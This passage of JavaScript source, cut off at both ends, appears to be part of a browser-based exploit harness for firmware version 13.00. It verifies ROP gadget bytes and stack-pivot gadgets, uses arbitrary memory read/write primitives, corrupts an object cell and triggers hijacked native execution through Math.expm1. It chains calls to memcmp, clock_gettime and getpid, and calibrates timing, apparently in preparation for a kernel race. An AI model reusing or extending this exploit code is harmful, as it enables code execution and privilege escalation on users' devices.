const reached = reachedMarker.dv.getUint32(0, true) >>> 0;
const aborted = abortMarker.dv.getUint32(0, true) >>> 0;
const capped = capMarker.dv.getUint32(0, true) >>> 0;
let path = "none";
if (reached === REACHED_MARKER && aborted === 0
&& capped === 0) path = "reached";
else if (aborted === ABORT_MARKER && reached === 0
&& capped === 0) path = "forced-abort";
else if (capped === CAP_MARKER && reached === 0
&& aborted === 0) path = "cap-abort";
const markerCanaries = function (b) {
return b.dv.getUint32(4, true) === 0
&& b.dv.getUint32(8, true) === TAIL_CANARY0
&& b.dv.getUint32(12, true) === TAIL_CANARY1;
};
const canariesOk
= record.dv.getUint32(0x30, true) === RECORD_CANARY0
&& record.dv.getUint32(0x34, true) === RECORD_CANARY1
&& record.dv.getUint32(0x38, true) === TAIL_CANARY0
&& record.dv.getUint32(0x3c, true) === TAIL_CANARY1
&& counter.dv.getUint32(4, true) === TAIL_CANARY0
&& counter.dv.getUint32(8, true) === TAIL_CANARY1
&& markerCanaries(reachedMarker)
&& markerCanaries(abortMarker)
&& markerCanaries(capMarker);
let actionEvidence = null;
let actionIsolationOk = true;
if (handoffMode) {
let inputsIntact = true;
for (let i = 0; i < ACTION_BYTES; i++) {
const v = (0x31 + i * 73) & 0xff;
inputsIntact = inputsIntact
&& actionA.u8[i] === v
&& actionB.u8[i] === v;
}
const inputTailsIntact
= actionA.dv.getUint32(ACTION_BYTES, true)
=== TAIL_CANARY0
&& actionA.dv.getUint32(ACTION_BYTES + 4, true)
=== TAIL_CANARY1
&& actionA.dv.getUint32(ACTION_BYTES + 8, true)
=== RECORD_CANARY0
&& actionA.dv.getUint32(ACTION_BYTES + 12, true)
=== RECORD_CANARY1
&& actionB.dv.getUint32(ACTION_BYTES, true)
=== TAIL_CANARY0
&& actionB.dv.getUint32(ACTION_BYTES + 4, true)
=== TAIL_CANARY1
&& actionB.dv.getUint32(ACTION_BYTES + 8, true)
=== RECORD_CANARY0
&& actionB.dv.getUint32(ACTION_BYTES + 12, true)
=== RECORD_CANARY1;
const rcLo = actionRc.dv.getUint32(0, true) >>> 0;
const rcHi = actionRc.dv.getUint32(4, true) >>> 0;
const rcTailIntact
= actionRc.dv.getUint32(8, true) === TAIL_CANARY0
&& actionRc.dv.getUint32(12, true)
=== TAIL_CANARY1;
const invoked = rcLo === 0 && rcHi === 0;
const skipped = rcLo === ACTION_RC_SENTINEL
&& rcHi === ((ACTION_RC_SENTINEL
^ 0xffffffff) >>> 0);
const shouldInvoke = expectedPath === "reached";
actionIsolationOk = inputsIntact && inputTailsIntact
&& rcTailIntact
&& (shouldInvoke
? invoked && reached === REACHED_MARKER
: skipped && reached === 0);
actionEvidence = {
expected: shouldInvoke ? "invoked" : "skipped",
observed: invoked ? "invoked"
: (skipped ? "skipped" : "corrupt-or-unknown"),
rcLow: "0x" + hex32(rcLo),
rcHigh: "0x" + hex32(rcHi),
inputBytes: ACTION_BYTES,
inputsIntact: inputsIntact,
inputTailsIntact: inputTailsIntact,
returnTailIntact: rcTailIntact,
callTargetIndex: 6,
returnStoreIndex: 9,
markerStoreIndex: 14,
markerPublishedAfterReturn: shouldInvoke
? invoked && reached === REACHED_MARKER
: reached === 0,
isolated: actionIsolationOk
};
}
const lowerDelta = u64Delta(lower, start);
const upperDelta = u64Delta(upper, lower);
const readySampleUntouched = upperSample.lo === 0
&& upperSample.hi === 0;
const deadlineOrder = expectedPath === "cap-abort"
? checksExecuted === HARD_CAP
&& readySampleUntouched
&& u64Cmp(end, lower) < 0
: checksExecuted > 0
&& u64Cmp(upperSample, lower) >= 0;
const upperOrder = expectedPath === "cap-abort"
? readySampleUntouched
: (expectedPath === "reached"
? u64Cmp(upperSample, upper) < 0
: u64Cmp(upperSample, upper) >= 0);
const lastPushIndex = checksExecuted > 0
? ENTRY_PREFIX_QWORDS
+ (checksExecuted - 1) * CHECK_QWORDS
+ CHECK_PUSH_OFFSET
: -1;
const deadlineDispatch = lastPushIndex >= 0
? qwordFromAddr(entryStart.add32(lastPushIndex * 8))
: null;
const readyDispatch = qwordFromAddr(
readyStart.add32(ready.pushIndex * 8));
const expectedDeadlineDispatch = path === "cap-abort"
? T.popRdx : T.popRsp;
const expectedReadyDispatch = path === "reached"
? T.popRdx : (path === "forced-abort"
? T.popRsp : T.pushRax);
const dispatchOk = !!deadlineDispatch
&& sameI64(new int64(deadlineDispatch.lo,
deadlineDispatch.hi),
expectedDeadlineDispatch)
&& sameI64(new int64(readyDispatch.lo,
readyDispatch.hi),
expectedReadyDispatch);
const countOk = remaining <= HARD_CAP
&& checksExecuted >= 1 && checksExecuted <= HARD_CAP
&& (path !== "cap-abort" || remaining === 0);
const endSampleWritten = end.lo !== 0 || end.hi !== 0;
const serializedSamplesExecuted = serializedMode
? 1 + checksExecuted
+ (readySampleUntouched ? 0 : 1)
+ (endSampleWritten ? 1 : 0)
: null;
const serializationOk = !serializedMode
|| (!!serializationAudit
&& serializationAudit.allRdtscSitesSerialized
&& endSampleWritten);
const casePassed = path === expectedPath && canariesOk
&& lowerDelta === (lowerCycles >>> 0)
&& upperDelta === (upperSlackCycles >>> 0)
&& deadlineOrder && upperOrder && dispatchOk && countOk
&& u64Cmp(end, upperSample) >= 0
&& actionIsolationOk && serializationOk;
return {
name: name, expectedPath: expectedPath, path: path,
passed: casePassed, lowerCycles: lowerCycles >>> 0,
upperSlackCycles: upperSlackCycles >>> 0,
startTsc: start.hex, lowerTsc: lower.hex,
upperTsc: upper.hex, upperSampleTsc: upperSample.hex,
endTsc: end.hex, lowerDeltaObserved: lowerDelta,
upperDeltaObserved: upperDelta,
remainingCount: remaining,
checksExecuted: checksExecuted,
clockElapsedNs: after.ns - before.ns,
markers: { reached: "0x" + hex32(reached),
forcedAbort: "0x" + hex32(aborted),
capAbort: "0x" + hex32(capped) },
dispatch: {
deadlineSlot: deadlineDispatch,
expectedDeadline: "0x" + hex32(
expectedDeadlineDispatch.hi)
+ hex32(expectedDeadlineDispatch.low),
upperSlot: readyDispatch,
expectedUpper: "0x" + hex32(
expectedReadyDispatch.hi)
+ hex32(expectedReadyDispatch.low),
matched: dispatchOk },
action: actionEvidence,
canariesIntact: canariesOk,
deadlineOrder: deadlineOrder,
upperOrder: upperOrder,
counterResetAtStart: HARD_CAP,
serialization: serializedMode ? {
allRdtscSitesSerialized:
serializationAudit.allRdtscSitesSerialized,
plannedRdtscSites:
serializationAudit.plannedRdtscSites,
matchedRdtscSites:
serializationAudit.matchedRdtscSites,
executedSamples: serializedSamplesExecuted,
entrySamples: 1 + checksExecuted,
readySampleExecuted: !readySampleUntouched,
finishSampleExecuted: endSampleWritten,
loopRdiRestore:
serializationAudit.loopRdiRestore,
contexts: serializationAudit.contexts
} : null
};
};
try {
const reachedCase = runCase("reached", LOWER_CYCLES,
UPPER_SLACK_CYCLES,
"reached");
const forcedAbortCase = runCase("forced-abort", 0, 0,
"forced-abort");
const capAbortCase = runCase("cap-abort",
CAP_FUTURE_CYCLES, 0,
"cap-abort");
result.cases = { reached: reachedCase,
forcedAbort: forcedAbortCase,
capAbort: capAbortCase };
let serializationPassed = true;
if (serializedMode) {
const serializedCases = [reachedCase,
forcedAbortCase,
capAbortCase];
let planned = 0, executed = 0;
let loopRecordBaseRestored = true;
for (let i = 0; i < serializedCases.length; i++) {
const evidence = serializedCases[i].serialization;
serializationPassed = serializationPassed
&& !!evidence
&& evidence.allRdtscSitesSerialized;
loopRecordBaseRestored
= loopRecordBaseRestored && !!evidence
&& !!evidence.loopRdiRestore
&& evidence.loopRdiRestore.passed;
if (evidence) {
planned += evidence.plannedRdtscSites;
executed += evidence.executedSamples;
}
}
result.serialization.plannedRdtscSites = planned;
result.serialization.executedSamples = executed;
result.serialization.allRdtscSitesSerialized
= serializationPassed;
result.serialization.allExecutedSamplesSerialized
= serializationPassed && executed > 0;
result.serialization.loopRecordBaseRestored
= loopRecordBaseRestored;
result.serialization.stackSequenceQwords
= TSC_SEQUENCE_QWORDS;
result.serialization.checkQwords = CHECK_QWORDS;
result.serialization.cpuidInputs
= { leaf: 0, subleaf: 0 };
result.serialization.rbxPreservedByMatchedHelper
= result.serialization.cpuidSignatureMatched;
result.serialization.executedGadgetsBetweenCpuidAndRdtsc
= 0;
}
if (handoffMode) {
result.externalAction.validWindowInvoked
= !!reachedCase.action
&& reachedCase.action.observed === "invoked";
result.externalAction.lateWindowSkipped
= !!forcedAbortCase.action
&& forcedAbortCase.action.observed === "skipped";
result.externalAction.hardCapSkipped
= !!capAbortCase.action
&& capAbortCase.action.observed === "skipped";
result.externalAction.handoffContractPassed
= result.externalAction.validWindowInvoked
&& result.externalAction.lateWindowSkipped
&& result.externalAction.hardCapSkipped;
result.forcedAbortBeforeExternalAction
= result.externalAction.lateWindowSkipped
&& result.externalAction.hardCapSkipped;
}
result.passed = reachedCase.passed
&& forcedAbortCase.passed
&& capAbortCase.passed
&& serializationPassed
&& (!handoffMode
|| result.externalAction.handoffContractPassed);
result.stage = result.passed ? "complete"
: "case-verification";
return result;
} catch (e) {
return reject("exception",
(e && e.message) ? e.message : String(e));
}
};
const hrtTscHandoffProof = function () {
return hrtTscDeadlineProof("userland-memcmp-handoff");
};
const hrtSerializedTscProof = function () {
return hrtTscDeadlineProof("serialized-cpuid");
};
const hrtNativeBranchProof = function () {
const BYTES = 32;
const RET_SENTINEL = 0x6f17a2c5;
const CANARY0 = 0xa17ec04d;
const CANARY1 = 0x59b3d26f;
const CANARY2 = 0x6d8c2a41;
const CANARY3 = 0x17e4b395;
const SUCCESS_MARKER = 0x50415353;
const RC_ABORT_MARKER = 0x52434142;
const CMP_ABORT_MARKER = 0x434d4142;
const SECOND_MARKER = 0x53454332;
const result = {
proof: "HRT-NATIVE-BRANCH-SAFE", firmware: key,
passed: false, stage: null, error: null,
destructiveWorkAttempted: false,
kernelWorkAttempted: false,
kernelRaceAttempted: false,
kernelWriteAttempted: false,
kernelObjectsCreated: false,
hrtObjectCreated: false, signalUsed: false,
schedulingMutated: false, jitUsed: false,
syscallsUsed: [], nativeTargets: ["verified-userland-memcmp"],
branchPolicy: "default-abort; rc==0 selects continuation",
truthTableComplete: false, readyForRisk: false,
gates: [], cases: null
};
const reject = function (stage, detail) {
result.stage = stage;
if (detail !== undefined) result.error = detail;
return result;
};
if (key !== "13.00") return reject("fw13.00-only");
const wk = function (rva) { return g(rva); };
const gateSpecs = [
{ name: "POP_RAX_RET", rva: off.wk_POP_RAX_RET,
addr: wk(off.wk_POP_RAX_RET), bind: "POP_RAX_RET",
bytes: [0x58,0xc3] },
{ name: "POP_RCX_RET", rva: off.wk_POP_RCX_RET,
addr: wk(off.wk_POP_RCX_RET), bind: "POP_RCX_RET",
bytes: [0x59,0xc3] },
{ name: "POP_RDX_RET", rva: off.wk_POP_RDX_RET,
addr: wk(off.wk_POP_RDX_RET), bind: "POP_RDX_RET",
bytes: [0x5a,0xc3] },
{ name: "POP_RDI_RET", rva: off.wk_POP_RDI_RET,
addr: wk(off.wk_POP_RDI_RET), bind: "POP_RDI_RET",
bytes: [0x5f,0xc3] },
{ name: "POP_RSI_RET", rva: off.wk_POP_RSI_RET,
addr: wk(off.wk_POP_RSI_RET), bind: "POP_RSI_RET",
bytes: [0x5e,0xc3] },
{ name: "POP_RSP_RET", rva: 0x6f017,
addr: wk(0x6f017), bytes: [0x5c,0xc3] },
{ name: "MOV_PTR_RDI_RAX_RET",
rva: off.wk_MOV_QWORD_PTR_RDI_RAX_RET,
addr: wk(off.wk_MOV_QWORD_PTR_RDI_RAX_RET),
bind: "MOV_RDI_RAX_RET",
bytes: [0x48,0x89,0x07,0xc3] },
{ name: "LEAVE_RET", rva: off.wk_LEAVE_RET,
addr: wk(off.wk_LEAVE_RET), bind: "LEAVE_RET",
bytes: [0xc9,0xc3] },
{ name: "ADD_RAX_RCX_RET", rva: 0x80f67,
addr: wk(0x80f67),
bytes: [0x48,0x01,0xc8,0xc3] },
{ name: "CMOVE_RAX_RCX_RET", rva: 0x91fae,
addr: wk(0x91fae),
bytes: [0x48,0x0f,0x44,0xc1,0xc3] },
{ name: "PUSH_RAX_RET", rva: 0x58dd3,
addr: wk(0x58dd3), bytes: [0x50,0xc3] },
{ name: "PIVOT_G0", rva: off.wk_MOV_RDI_RSI_30_CALL,
addr: wk(off.wk_MOV_RDI_RSI_30_CALL), bind: "G0",
bytes: [0x48,0x8b,0x7e,0x30,0x48,0x8b,0x07,0xff,0x10] },
{ name: "PIVOT_G1", rva: off.wk_POP_RAX_MOV_RAX_JMP_18,
addr: wk(off.wk_POP_RAX_MOV_RAX_JMP_18), bind: "G1",
bytes: [0x58,0x48,0x8b,0x07,0xff,0x60,0x18] },
{ name: "PIVOT_G2", rva: off.wk_PUSH_RBP_MOV_RBP_RSP_10,
addr: wk(off.wk_PUSH_RBP_MOV_RBP_RSP_10), bind: "G2",
bytes: [0x55,0x48,0x89,0xe5,0x48,0x8b,0x07,0xff,0x50,0x10] },
{ name: "PIVOT_G3", rva: off.wk_MOV_RDI_RAX_8_CALL_20,
addr: wk(off.wk_MOV_RDI_RAX_8_CALL_20), bind: "G3",
bytes: [0x48,0x8b,0x78,0x08,0x48,0x8b,0x07,0xff,0x50,0x20] },
{ name: "PIVOT_G4", rva: off.wk_MOV_RDX_RAX_18_CALL_10,
addr: wk(off.wk_MOV_RDX_RAX_18_CALL_10), bind: "G4",
bytes: [0x48,0x8b,0x50,off.pivot_view_sp,
0x48,0x8b,0x07,0xff,0x50,0x10] },
{ name: "PIVOT_G5", rva: off.wk_PUSH_RDX_POP_RSP_RET,
addr: wk(off.wk_PUSH_RDX_POP_RSP_RET), bind: "G5",
bytes: [0x52,0x5c,0xc3] }
];
let allGates = true;
for (let i = 0; i < gateSpecs.length; i++) {
const s = gateSpecs[i], got = [];
let readError = null;
try {
for (let j = 0; j < s.bytes.length; j++)
got.push(p.read1(s.addr.add32(j)) & 0xff);
} catch (e) {
readError = (e && e.message) ? e.message : String(e);
}
let bytesOk = !readError && got.length === s.bytes.length;
for (let j = 0; bytesOk && j < s.bytes.length; j++)
bytesOk = got[j] === s.bytes[j];
const bindingOk = !s.bind
|| (!!G[s.bind] && sameI64(G[s.bind], s.addr));
const matched = bytesOk && bindingOk;
allGates = allGates && matched;
result.gates.push({ name: s.name,
rva: "0x" + (s.rva >>> 0).toString(16),
expected: hexBytes(s.bytes), got: hexBytes(got),
bindingMatched: bindingOk, matched: matched,
error: readError });
}
if (!allGates) return reject("runtime-byte-gate");
const memcmpTarget = hrtVerifiedMemcmpTarget();
if (!memcmpTarget) return reject("userland-memcmp-signature");
result.memcmpTarget = memcmpTarget.toString();
result.memcmpSignatureMatched = true;
const T = {
popRax: wk(off.wk_POP_RAX_RET),
popRcx: wk(off.wk_POP_RCX_RET),
popRdx: wk(off.wk_POP_RDX_RET),
popRdi: wk(off.wk_POP_RDI_RET),
popRsi: wk(off.wk_POP_RSI_RET),
popRsp: wk(0x6f017),
store: wk(off.wk_MOV_QWORD_PTR_RDI_RAX_RET),
leave: wk(off.wk_LEAVE_RET),
add: wk(0x80f67), cmove: wk(0x91fae),
pushRax: wk(0x58dd3)
};
const ctxStart = function (c) {
return p.read8(c.P.add32(off.pivot_view_sp));
};
const guarded = function () {
const b = alloc(0x10);
b.u8.fill(0);
b.dv.setUint32(8, CANARY0, true);
b.dv.setUint32(12, CANARY1, true);
return b;
};
const guardedReturn = function () {
const b = guarded();
b.dv.setUint32(0, RET_SENTINEL, true);
b.dv.setUint32(4,
(RET_SENTINEL ^ 0xffffffff) >>> 0, true);
return b;
};
const guardOk = function (b) {
return b.dv.getUint32(8, true) === CANARY0
&& b.dv.getUint32(12, true) === CANARY1;
};
const markerValue = function (b) {
return { lo: b.dv.getUint32(0, true) >>> 0,
hi: b.dv.getUint32(4, true) >>> 0 };
};
const returnValue = function (b) {
const v = markerValue(b);
return { low: "0x" + v.lo.toString(16).padStart(8, "0"),
high: "0x" + v.hi.toString(16).padStart(8, "0"),
i32: v.lo | 0, zero: v.lo === 0 && v.hi === 0,
sentinel: v.lo === RET_SENTINEL
&& v.hi === ((RET_SENTINEL
^ 0xffffffff) >>> 0) };
};
const terminal = function (markerAddr, marker) {
return [
T.popRax, marker, T.popRdi, markerAddr, T.store,
T.popRax, JSVALUE_UNDEFINED, T.leave
];
};
const failClosedSuffix = function (continueStart,
abortStart) {
const insts = [
T.popRcx, 0, T.add,
T.popRax, T.popRdx,
T.popRcx, T.popRsp,
T.cmove, T.pushRax,
continueStart,
T.popRsp, abortStart
];
return { insts: insts, pushOffset: 8 };
};
const inputPair = function (seed, equal) {
const a = alloc(BYTES + 0x10);
const b = alloc(BYTES + 0x10);
a.u8.fill(0); b.u8.fill(0);
for (let i = 0; i < BYTES; i++) {
const v = (seed + i * 73) & 0xff;
a.u8[i] = v; b.u8[i] = v;
}
if (!equal) b.u8[BYTES >>> 1] ^= 0x80;
const tails = [CANARY0, CANARY1, CANARY2, CANARY3];
for (let i = 0; i < tails.length; i++) {
a.dv.setUint32(BYTES + i * 4, tails[i], true);
b.dv.setUint32(BYTES + i * 4, tails[i], true);
}
const expectedA = Array.prototype.slice.call(a.u8, 0, BYTES);
const expectedB = Array.prototype.slice.call(b.u8, 0, BYTES);
return { a: a, b: b, expectedA: expectedA,
expectedB: expectedB, equal: equal };
};
const pairIntact = function (pair) {
for (let i = 0; i < BYTES; i++)
if (pair.a.u8[i] !== pair.expectedA[i]
|| pair.b.u8[i] !== pair.expectedB[i])
return false;
const tails = [CANARY0, CANARY1, CANARY2, CANARY3];
for (let i = 0; i < tails.length; i++)
if (pair.a.dv.getUint32(BYTES + i * 4, true)
!== tails[i]
|| pair.b.dv.getUint32(BYTES + i * 4, true)
!== tails[i])
return false;
return true;
};
const slotEvidence = function (start, index, expected) {
const got = p.read8(start.add32(index * 8));
return { got: got.toString(), expected: expected.toString(),
matched: sameI64(got, expected) };
};
const triggerPrepared = function (c) {
cellCorrupted = true;
try {
p.write8(mainPivotAddr, c.S);
Math.expm1(mainPivotObj);
} finally {
p.write8(mainPivotAddr, mainSavedCell);
cellCorrupted = false;
}
};
const runCase = function (name, rcZero, cmpZero) {
const rcPair = inputPair(0x21, rcZero);
const cmpPair = inputPair(0x61, cmpZero);
const rcRecord = guardedReturn();
const cmpRecord = guardedReturn();
const success = guarded(), rcAbort = guarded();
const cmpAbort = guarded(), secondEntered = guarded();
const entryCtx = makeCtx("native-branch-" + name
+ "-rc", 0x1000);
const secondCtx = makeCtx("native-branch-" + name
+ "-memcmp", 0x1000);
const successCtx = makeCtx("native-branch-" + name
+ "-success", 0x400);
const rcAbortCtx = makeCtx("native-branch-" + name
+ "-rc-abort", 0x400);
const cmpAbortCtx = makeCtx("native-branch-" + name
+ "-cmp-abort", 0x400);
if (!entryCtx || !secondCtx || !successCtx
|| !rcAbortCtx || !cmpAbortCtx)
throw new Error("case-context-allocation-" + name);
layout(successCtx,
terminal(success.addr, SUCCESS_MARKER), -1);
layout(rcAbortCtx,
terminal(rcAbort.addr, RC_ABORT_MARKER), -1);
layout(cmpAbortCtx,
terminal(cmpAbort.addr, CMP_ABORT_MARKER), -1);
const successStart = ctxStart(successCtx);
const rcAbortStart = ctxStart(rcAbortCtx);
const cmpAbortStart = ctxStart(cmpAbortCtx);
const cmpPrefix = [
T.popRax, SECOND_MARKER,
T.popRdi, secondEntered.addr, T.store,
T.popRdi, cmpPair.a.addr,
T.popRsi, cmpPair.b.addr,
T.popRdx, BYTES,
memcmpTarget,
T.popRdi, cmpRecord.addr, T.store
];
const cmpSuffix = failClosedSuffix(successStart,
cmpAbortStart);
const cmpInsts = cmpPrefix.concat(cmpSuffix.insts);
const cmpTargetIndex = 11;
const cmpPushIndex = cmpPrefix.length
+ cmpSuffix.pushOffset;
layout(secondCtx, cmpInsts, cmpTargetIndex);
const secondStart = ctxStart(secondCtx);
const rcPrefix = [
T.popRdi, rcPair.a.addr,
T.popRsi, rcPair.b.addr,
T.popRdx, BYTES,
memcmpTarget,
T.popRdi, rcRecord.addr, T.store
];
const rcSuffix = failClosedSuffix(secondStart,
rcAbortStart);
const rcInsts = rcPrefix.concat(rcSuffix.insts);
const rcTargetIndex = 6;
const rcPushIndex = rcPrefix.length
+ rcSuffix.pushOffset;
layout(entryCtx, rcInsts, rcTargetIndex);
const entryStart = ctxStart(entryCtx);
triggerPrepared(entryCtx);
const sv = markerValue(success);
const rv = markerValue(rcAbort);
const cv = markerValue(cmpAbort);
const ev = markerValue(secondEntered);
let path = "none";
if (sv.lo === SUCCESS_MARKER && sv.hi === 0
&& rv.lo === 0 && rv.hi === 0
&& cv.lo === 0 && cv.hi === 0)
path = "success";
else if (rv.lo === RC_ABORT_MARKER && rv.hi === 0
&& sv.lo === 0 && sv.hi === 0
&& cv.lo === 0 && cv.hi === 0)
path = "rc-abort";
else if (cv.lo === CMP_ABORT_MARKER && cv.hi === 0
&& sv.lo === 0 && sv.hi === 0
&& rv.lo === 0 && rv.hi === 0)
path = "memcmp-abort";
const expectedPath = !rcZero ? "rc-abort"
: (cmpZero ? "success" : "memcmp-abort");
const rcObserved = returnValue(rcRecord);
const cmpObserved = returnValue(cmpRecord);
const rcValueOk = rcZero ? rcObserved.zero
: !rcObserved.zero && !rcObserved.sentinel;
const secondExpected = rcZero;
const secondWasEntered
= ev.lo === SECOND_MARKER && ev.hi === 0;
const secondEntryOk = secondExpected
? secondWasEntered
: ev.lo === 0 && ev.hi === 0;
const cmpValueOk = secondExpected
? (cmpZero ? cmpObserved.zero
: !cmpObserved.zero
&& !cmpObserved.sentinel)
: cmpObserved.sentinel;
const rcDispatch = slotEvidence(entryStart, rcPushIndex,
rcZero ? T.popRsp : T.popRdx);
const cmpDispatch = slotEvidence(secondStart, cmpPushIndex,
!secondExpected ? T.pushRax
: (cmpZero ? T.popRsp : T.popRdx));
const canariesIntact = guardOk(rcRecord)
&& guardOk(cmpRecord) && guardOk(success)
&& guardOk(rcAbort) && guardOk(cmpAbort)
&& guardOk(secondEntered)
&& pairIntact(rcPair) && pairIntact(cmpPair);
const passed = path === expectedPath && rcValueOk
&& secondEntryOk && cmpValueOk
&& rcDispatch.matched && cmpDispatch.matched
&& canariesIntact;
return {
name: name, passed: passed,
expected: { rcZero: rcZero, memcmpZero: cmpZero,
path: expectedPath,
secondGateEntered: secondExpected },
path: path, rcReturn: rcObserved,
memcmpReturn: cmpObserved,
secondGateEntered: secondWasEntered,
secondGateExpectationMatched: secondEntryOk,
dispatch: { rc: rcDispatch, memcmp: cmpDispatch },
markers: {
success: "0x" + sv.lo.toString(16),
rcAbort: "0x" + rv.lo.toString(16),
memcmpAbort: "0x" + cv.lo.toString(16),
secondEntered: "0x" + ev.lo.toString(16)
},
inputsAndCanariesIntact: canariesIntact
};
};
try {
const allZero = runCase("rc0-cmp0", true, true);
const rcNonzero = runCase("rcnz-cmp0", false, true);
const cmpNonzero = runCase("rc0-cmpnz", true, false);
const bothNonzero = runCase("rcnz-cmpnz", false, false);
result.cases = { rc0Memcmp0: allZero,
rcNonzero: rcNonzero,
memcmpNonzero: cmpNonzero,
bothNonzero: bothNonzero };
result.truthTableComplete = allZero.passed
&& rcNonzero.passed && cmpNonzero.passed
&& bothNonzero.passed;
result.passed = result.truthTableComplete;
result.stage = result.passed ? "complete"
: "truth-table-verification";
return result;
} catch (e) {
return reject("exception",
(e && e.message) ? e.message : String(e));
}
};
const hrtNativePacerProof = function (count) {
const CLOCK_MONOTONIC = 4, TRIALS = 7;
count = count === undefined ? 720 : (count | 0);
if (count < 1 || count > 760)
return { proof: "HRT-NATIVE-PACER-SAFE", passed: false,
error: "count must be 1..760" };
const readNs = function (ts) {
const secLo = ts.dv.getUint32(0, true) >>> 0;
const secHi = ts.dv.getInt32(4, true);
const nsec = ts.dv.getUint32(8, true) >>> 0;
if (secHi < 0 || nsec >= 1000000000) return NaN;
return (secHi * 4294967296 + secLo) * 1000000000 + nsec;
};
const run = function (n) {
const t0 = alloc(0x10), t1 = alloc(0x10);
const rc0 = alloc(8), rc1 = alloc(8), sink = alloc(8);
t0.u8.fill(0); t1.u8.fill(0);
rc0.u8.fill(0); rc1.u8.fill(0); sink.u8.fill(0);
let b = chain(paceCtx)
.args([CLOCK_MONOTONIC, t0.addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(rc0.addr);
for (let i = 0; i < n; i++) {
b = b.call(stubAddr.get(SYS.getpid)).saveRax(sink.addr);
}
b = b.args([CLOCK_MONOTONIC, t1.addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(rc1.addr);
const done = b.end();
fireCtx(paceCtx, done.insts, done.targetIdx);
const r0 = rc0.dv.getInt32(0, true);
const r1 = rc1.dv.getInt32(0, true);
const a = readNs(t0), z = readNs(t1);
return { ok: r0 === 0 && r1 === 0
&& Number.isFinite(a) && Number.isFinite(z)
&& z >= a,
rc: [r0, r1], elapsedNs: z - a };
};
const base = [], paced = [];
for (let i = 0; i < TRIALS; i++) {
const a = run(0), b = run(count);
if (!a.ok || !b.ok)
return { proof: "HRT-NATIVE-PACER-SAFE", passed: false,
stage: "trial-" + i, baseline: a, paced: b };
base.push(a.elapsedNs); paced.push(b.elapsedNs);
}
base.sort(function (a, b) { return a - b; });
paced.sort(function (a, b) { return a - b; });
const mid = (TRIALS / 2) | 0;
const baseP50 = base[mid], pacedP50 = paced[mid];
const net = pacedP50 - baseP50;
const perCall = net / count;
const calls400 = perCall > 0
? Math.round(Math.max(0, 400000 - baseP50) / perCall) : 0;
return {
proof: "HRT-NATIVE-PACER-SAFE", firmware: key,
destructiveWorkAttempted: false, passed: perCall > 0,
trials: TRIALS, calls: count,
baselineNs: { min: base[0], p50: baseP50,
max: base[TRIALS - 1] },
pacedNs: { min: paced[0], p50: pacedP50,
max: paced[TRIALS - 1] },
netP50Ns: net,
nsPerGetpid: Math.round(perCall),
estimatedCallsFor400us: calls400,
fitsCurrentChain: calls400 >= 1 && calls400 <= 760,
pacedSpreadNs: paced[TRIALS - 1] - paced[0]
};
};
const hrtNativeRetPacerProof = function (count, trials) {
const CLOCK_MONOTONIC = 4;
const RET = G.POP_RAX_RET.add32(1);
count = count === undefined ? 60000 : (count | 0);
trials = trials === undefined ? 7 : (trials | 0);
if (count < 2 || count > 120000 || (count & 1))
return { proof: "HRT-NATIVE-RET-PACER-SAFE",
passed: false,
error: "count must be even and 2..120000" };
if (trials < 3 || trials > 9)
return { proof: "HRT-NATIVE-RET-PACER-SAFE",
passed: false,
error: "trials must be 3..9" };
if (!retPaceCtx)
retPaceCtx = makeCtx("native-ret-pacer", 0x100000);
if (!retPaceCtx)
return { proof: "HRT-NATIVE-RET-PACER-SAFE",
passed: false, stage: "context" };
const readNs = function (ts) {
const lo = ts.dv.getUint32(0, true) >>> 0;
const hi = ts.dv.getInt32(4, true);
const ns = ts.dv.getUint32(8, true) >>> 0;
if (hi < 0 || ns >= 1000000000) return NaN;
return (hi * 4294967296 + lo) * 1000000000 + ns;
};
const run = function (n) {
const t0 = alloc(0x10), t1 = alloc(0x10);
const rc0 = alloc(8), rc1 = alloc(8);
t0.u8.fill(0); t1.u8.fill(0);
rc0.u8.fill(0); rc1.u8.fill(0);
let b = chain(retPaceCtx)
.args([CLOCK_MONOTONIC, t0.addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(rc0.addr)
.rawRepeat(RET, n)
.args([CLOCK_MONOTONIC, t1.addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(rc1.addr);
const done = b.end();
fireCtx(retPaceCtx, done.insts, done.targetIdx);
const a = readNs(t0), z = readNs(t1);
const r0 = rc0.dv.getInt32(0, true);
const r1 = rc1.dv.getInt32(0, true);
return { ok: r0 === 0 && r1 === 0
&& Number.isFinite(a)
&& Number.isFinite(z) && z >= a,
rc: [r0, r1], elapsedNs: z - a };
};
const baseline = [], paced = [];
for (let i = 0; i < trials; i++) {
const a = run(0), z = run(count);
if (!a.ok || !z.ok)
return { proof: "HRT-NATIVE-RET-PACER-SAFE",
passed: false, stage: "trial-" + i,
baseline: a, paced: z };
baseline.push(a.elapsedNs); paced.push(z.elapsedNs);
}
baseline.sort(function (a, b) { return a - b; });
paced.sort(function (a, b) { return a - b; });
const mid = (trials / 2) | 0;
const baseP50 = baseline[mid], paceP50 = paced[mid];
const net = paceP50 - baseP50;
const nsPerRet = net / count;
const targetCalls = nsPerRet > 0
? Math.round(Math.max(0, 410000 - baseP50) / nsPerRet)
: 0;
return {
proof: "HRT-NATIVE-RET-PACER-SAFE", firmware: key,
destructiveWorkAttempted: false,
noHrtObject: true, noSignal: true,
passed: nsPerRet > 0, trials: trials, rets: count,
baselineNs: { min: baseline[0], p50: baseP50,
max: baseline[trials - 1] },
pacedNs: { min: paced[0], p50: paceP50,
max: paced[trials - 1] },
netP50Ns: net, nsPerRet: nsPerRet,
estimatedRetsFor410us: targetCalls + (targetCalls & 1),
pacedSpreadNs: paced[trials - 1] - paced[0],
fitsContext: targetCalls >= 2 && targetCalls <= 120000
};
};
const hrtNativeMemcmpPacerProof = function (count, trials) {
const CLOCK_MONOTONIC = 4, BYTES = 0x10000;
const GOT_MEMCMP = off.wk___imp_memcmp;
const SIG = [
0xe5894855, 0xd18948fc, 0x03e9c148, 0x75a748f3,
0xd189480f, 0x07e18348, 0x1175a6f3, 0xc35dc031
];
count = count === undefined ? 128 : (count | 0);
trials = trials === undefined ? 7 : (trials | 0);
if (count < 1 || count > 2048)
return { proof: "HRT-NATIVE-MEMCMP-PACER-SAFE",
passed: false,
error: "count must be 1..2048" };
if (trials < 3 || trials > 9)
return { proof: "HRT-NATIVE-MEMCMP-PACER-SAFE",
passed: false,
error: "trials must be 3..9" };
if (!(GOT_MEMCMP >= 0))
